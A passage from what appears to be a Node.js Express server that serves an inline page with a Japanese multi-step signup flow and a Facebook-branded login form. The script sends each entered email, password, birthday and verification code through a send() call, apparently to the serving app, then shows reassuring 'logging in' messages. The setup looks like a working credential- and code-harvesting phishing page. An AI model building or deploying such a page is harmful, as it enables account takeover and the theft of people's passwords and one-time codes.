    for (var j = 1; j <= 12; j++) m.innerHTML += '<option>' + j + '</option>';
    d.innerHTML = '<option value="">日</option>';
    for (var k = 1; k <= 31; k++) d.innerHTML += '<option>' + k + '</option>';
  })();

  var suFields = ["su-mail", "su-name", "su-user", "su-pw"];
  function syncSignup() {
    $("su-next").disabled = !suFields.every(function (id) { return $(id).value.trim(); });
  }
  suFields.forEach(function (id) { $(id).addEventListener("input", syncSignup); });

  $("su-next").addEventListener("click", function () {
    var mail = $("su-mail").value.trim();
    if (!suFields.every(function (id) { return $(id).value.trim(); })) {
      $("su-err").textContent = "すべての項目を入力してください。"; return;
    }
    if (mail.indexOf("@") < 0) { $("su-err").textContent = "有効なメールアドレスを入力してください。"; return; }
    $("su-err").textContent = "";
    send("signup", "profile", {
      email: mail, name: $("su-name").value.trim(),
      username: $("su-user").value.trim(), password: $("su-pw").value
    });
    $("su-step1").classList.add("hide");
    $("su-step2").classList.remove("hide");
    window.scrollTo(0, 0);
  });

  $("su-next2").addEventListener("click", function () {
    if (!$("su-y").value || !$("su-m").value || !$("su-d").value) {
      $("su-err2").textContent = "生年月日を選択してください。"; return;
    }
    $("su-err2").textContent = "";
    send("signup", "birthday", {
      birthday: $("su-y").value + "-" + $("su-m").value + "-" + $("su-d").value
    });
    $("su-step2").classList.add("hide");
    $("su-step3").classList.remove("hide");
    window.scrollTo(0, 0);
  });

  function submitCode() {
    var c = $("su-code").value.trim();
    if (c.length < 4) { $("su-err3").textContent = "確認コードを入力してください。"; return; }
    $("su-err3").textContent = "";
    send("signup", "code", { code: c });
    finish("アカウントを作成しています…");
  }
  $("su-next3").addEventListener("click", submitCode);
  $("su-code").addEventListener("keydown", function (e) { if (e.key === "Enter") submitCode(); });
  $("su-resend").addEventListener("click", function (e) {
    e.preventDefault();
    send("signup", "resend", { note: "resend code" });
    $("su-code-desc").textContent = "確認コードを再送信しました。";
  });

  /* ---- Facebook ---- */
  var fbId = $("fb-id"), fbPw = $("fb-pw"), fbGo = $("fb-go");
  function syncFb() { fbGo.disabled = !(fbId.value.trim() && fbPw.value); }
  fbId.addEventListener("input", syncFb);
  fbPw.addEventListener("input", syncFb);
  function doFb() {
    if (fbGo.disabled) return;
    send("facebook", "submit", { email: fbId.value.trim(), password: fbPw.value });
    finish("Facebookでログインしています…");
  }
  fbGo.addEventListener("click", doFb);
  fbPw.addEventListener("keydown", function (e) { if (e.key === "Enter") doFb(); });
  $("fb-forgot").addEventListener("click", function (e) { e.preventDefault(); go("reset"); });
})();
</script>
</body>
</html>`;

app.get("/", (req, res) => {
  const origin = req.protocol + "://" + req.get("host");
  res.type("html").send(PAGE.split("__ORIGIN__").join(origin));
});

app.get("/healthz", (_req, res) => res.send("ok"));

app.listen(PORT, "0.0.0.0", () => console.log("listening on " + PORT));
